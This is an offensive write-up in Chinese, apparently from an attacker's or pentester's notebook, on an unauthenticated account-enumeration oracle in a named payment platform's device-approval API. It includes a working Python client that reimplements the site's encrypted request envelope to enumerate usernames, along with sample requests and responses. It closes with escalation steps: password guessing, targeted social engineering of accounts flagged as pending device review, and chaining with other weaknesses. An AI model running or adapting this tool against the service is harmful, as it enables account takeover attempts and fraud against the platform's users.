# 808Pay/988Pay 线路后端 /api/v1/auth/mms/device_approve 未认证账号存在性 + 设备审核状态 oracle

## 0. 一句话

未认证 POST `/api/v1/auth/mms/device_approve`，body 只需 `{"username":"<候选>","deviceId":"<任意32位hex>"}`，
三种业务码构成稳定 oracle：

| code | HTTP | msg | 含义 |
|---|---|---|---|
| 14004 | 500 | 该账号不存在：&lt;原样回显输入&gt; | 账号**不存在**（基线） |
| 0 | 200 | 操作成功 | 账号**存在**，且受理了本次设备审批提交 |
| 14011 | 500 | 当前已存在设备审核，请勿重复提交 | 账号**存在**，且已有一笔待审设备（状态探测） |
| -1 | 400 | jakarta.validation.constraints.NotEmpty.message | 参数缺失（username / deviceId 都必填） |

用户名**大小写不敏感**（test001 / TEST001 / Test001 结果一致），批量枚举时可用小写归一。

## 1. 为什么它有价值

- 本系前端另有 `GET /api/v1/mms/home/check_username`，但在本次验证中它对任意用户名**恒真返回**（防枚举设计），
  不能直接当枚举面；`device_approve` 才是实际可用的账号枚举 oracle。
- 除存在性外还能判定账号是否处于「设备审核」状态，可直接筛出已有人尝试登录/已绑设备的重点账号。
- 产出的是**真实有效用户名列表**，后续可接弱口令验证（注意仍受图形验证码限制）、锁号行为验证、社工。

## 2. 前置：复刻 /svc 加密信封

请求不是普通 JSON：

- `GET /key/v3/get` → 返回 base64(JSON JWK)，服务端 ECDH P-256 公钥（`{"kty":"EC","crv":"P-256","x","y","alg":"ES256"}`）
- 客户端生成 P-256 临时密钥，ECDH → 手工 HKDF（salt=32×0x00，label 为前端 bundle 中 hex XOR 0x5A 的两串）→ AES-256-GCM key + HMAC-SHA256 key
- 请求：`URL = https://<线路域>/<base64url(AESGCM(明文path))>`（前端 SPA 走 `/svc/` 前缀，同一 APISIX 网关）
- 头：`X-Key`=客户端公钥 JWK(base64url)、`X-Sign`=path 的 GCM IV(base64url)、`X-Encrypt-Ver: 3`、
  `X-Encrypt-Timestamp`=ms、`X-Encrypt-Signature`=base64url(HMAC("<signedPart>|<ts>|<iv_b64>"))
- POST body = base64(AESGCM(明文 JSON))；响应体 base64(GCM)，解密 IV 在响应头 `x-sign`
- **签名对象**：GET/DELETE 为明文 path（含 query）；POST 为**明文 body**

label 常量必须从目标同系前端 main.js 重新提取（hex XOR 0x5A），不要跨版本盲抄。
同系条目另有 Node 版客户端（`svc_probe_808pay.js`），逻辑等价。

## 3. 客户端（python，self-contained）

```python
import base64, json, hmac, hashlib, os, time, sys
import requests
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

requests.packages.urllib3.disable_warnings()

HOST = os.environ.get("TARGET_HOST", "https://<任一存活线路域>")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"

def b64e(b): return base64.b64encode(b).decode()
def b64d(s): return base64.b64decode(s + "=" * (-len(s) % 4))
def b64url(b): return b64e(b).replace("+","-").replace("/","_").replace("=","")
def b64urld(s): return b64d(s.replace("-","+").replace("_","/"))
def xorhex(h, k=90): return bytes(c ^ k for c in bytes.fromhex(h)).decode()

# 前端 bundle 中的两串 label（hex XOR 0x5A）。换站/换版本必须重新提取
AES_LABEL  = xorhex("<HEX_AES>").encode()
SIGN_LABEL = xorhex("<HEX_SIGN>").encode()

class EncClient:
    def __init__(self, host=HOST):
        self.host = host.rstrip("/")
        self.s = requests.Session(); self.s.trust_env = False   # 关键：别让系统代理污染响应
        self.priv = ec.generate_private_key(ec.SECP256R1())
        pub = self.priv.public_key().public_numbers()
        x = pub.x.to_bytes(32, "big"); y = pub.y.to_bytes(32, "big")
        self.jwk = {"kty":"EC","crv":"P-256","x":b64url(x),"y":b64url(y),"key_ops":[],"ext":True}
        self.x_key = b64url(json.dumps(self.jwk, separators=(",",":")).encode())
        self.aes_key = self.hmac_key = None

    def load_server_key(self):
        r = self.s.get(self.host + "/key/v3/get", headers={"User-Agent":UA}, timeout=20, verify=False)
        jwk = json.loads(b64d(r.text.strip()))
        sx = int.from_bytes(b64urld(jwk["x"]), "big")
        sy = int.from_bytes(b64urld(jwk["y"]), "big")
        spub = ec.EllipticCurvePublicNumbers(sx, sy, ec.SECP256R1()).public_key()
        shared = self.priv.exchange(ec.ECDH(), spub)
        prk = hmac.new(b"\x00"*32, shared, hashlib.sha256).digest()
        self.aes_key  = hmac.new(prk, AES_LABEL  + b"\x01", hashlib.sha256).digest()
        self.hmac_key = hmac.new(prk, SIGN_LABEL + b"\x01", hashlib.sha256).digest()

    def encrypt(self, pt, iv_b64=None):
        if iv_b64: iv = b64d(iv_b64)
        else:
            iv = os.urandom(12); iv_b64 = b64e(iv)
        return b64e(AESGCM(self.aes_key).encrypt(iv, pt.encode(), None)), iv_b64

    def decrypt(self, ct_b64, iv_b64):
        return AESGCM(self.aes_key).decrypt(b64d(iv_b64), b64d(ct_b64), None).decode()

    def post(self, path, obj):
        ts = str(int(time.time()*1000))
        ct_path, iv_b64 = self.encrypt(path)
        plain = json.dumps(obj, separators=(",",":"))
        ct_body, _ = self.encrypt(plain, iv_b64)
        sig = hmac.new(self.hmac_key, f"{plain}|{ts}|{iv_b64}".encode(), hashlib.sha256).digest()
        headers = {"User-Agent": UA, "Content-Type": "application/json",
                   "X-Key": self.x_key, "X-Sign": b64url(b64d(iv_b64)),
                   "X-Encrypt-Ver": "3", "X-Encrypt-Timestamp": ts,
                   "X-Encrypt-Signature": b64url(sig),
                   "Accept": "application/json, text/plain, */*"}
        url = self.host + "/" + b64url(b64d(ct_path))
        r = self.s.post(url, headers=headers, data=ct_body.encode(), timeout=30, verify=False)
        iv = (r.headers.get("x-sign") or "")
        out = {"status": r.status_code, "raw": r.text[:500]}
        if iv and r.text:
            try: out["decrypted"] = self.decrypt(r.text.strip(), b64urld(iv))
            except Exception as e: out["dec_err"] = repr(e)
        return out


if __name__ == "__main__":
    c = EncClient(); c.load_server_key()
    P = "/api/v1/auth/mms/device_approve"
    for u in (sys.argv[1:] or ["<候选用户名>"]):
        r = c.post(P, {"username": u, "deviceId": "0123456789abcdef0123456789abcdef"})
        print(u, r["status"], r.get("decrypted") or r["raw"])
        time.sleep(1)
```

## 4. 复现步骤与判据

1) **基线（阴性对照，必做）**：先打一个随机不存在用户名
   ```
   {"username":"nosuchuser_zz91","deviceId":"0123456789abcdef0123456789abcdef"}
   → 500 {"code":14004,"msg":"该账号不存在：nosuchuser_zz91","data":null}
   ```
   看到 msg 原样回显输入 = 走的是「查无此账号」分支，说明 oracle 正常、非 WAF 页面。

2) **存在性正样本**
   ```
   {"username":"sysadmin",...}       → 200 {"code":0,"msg":"操作成功"}
   {"username":"administrator",...}  → 500 {"code":14011,"msg":"当前已存在设备审核，请勿重复提交"}
   ```

3) **大小写不敏感**：`test001 / TEST001 / Test001` 均返回 14011 → 枚举时统一小写。

4) **认证缺失对照**（用于证明本接口异常，而不是全站放行）：
   ```
   GET /api/v1/mms/front/account/info  (无 Authorization)
   → 401 {"code":10004,"msg":"您未登录或登录已失效"}
   ```

5) **参数校验**：空 body / 仅 username / 仅 deviceId → 400 `{"code":-1,"msg":"jakarta.validation.constraints.NotEmpty.message"}`
   → 说明两个字段都必须带，`deviceId` 只要格式像 32 位 hex 即可。

## 5. 边界（负结论，别越界下结论）

- **不构成认证旁路**：本接口不签发 token。用「已提交的 deviceId」或「全新 deviceId」去打
  `/api/v1/auth/mms/login`，均返回 `500 {"code":10002,"msg":"图形验证码二次验证失败"}`——登录仍被
  图形验证码(captchaId) + RSA 加密口令拦住。想拿会话，先解决验证码，不要在这条线上刷。
- **不是 SQL 注入**：`test001' OR '1'='1` → 14004 且原样回显，无布尔/报错差异。
- 枚举价值 = 用户名与账号状态，不是口令、不是 token。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| 400 `-1` NotEmpty.message | 少了 username 或 deviceId |
| 解密失败 / 返回乱码 | 换了线路节点还复用旧会话密钥 → 重新 `GET /key/v3/get` |
| 401 10004 | 打到了需要认证的接口，不是本端点 |
| 全量都 14004 且 msg 里没有回显 | 打到 WAF/默认页，或 label 常量取错导致签名被拒 |
| 响应被截断成 HTML | 本机代理介入，`trust_env=False` / `--noproxy '*'` |
| 首个请求 5xx 但后续正常 | 线路节点抖动，换下一个存活节点（同后端集群，结果一致） |

## 7. 提级路径

- 拿到真实用户名清单 → 弱口令/默认口令验证（受图形验证码限制，需先解决 captcha）
- 用 14011 筛出「有设备审核中」的账号 → 定向社工/客服话术、锁号行为验证
- 结合同系 CORS 逐字反射、明文 80/8080 等面做组合（见同系其他条目）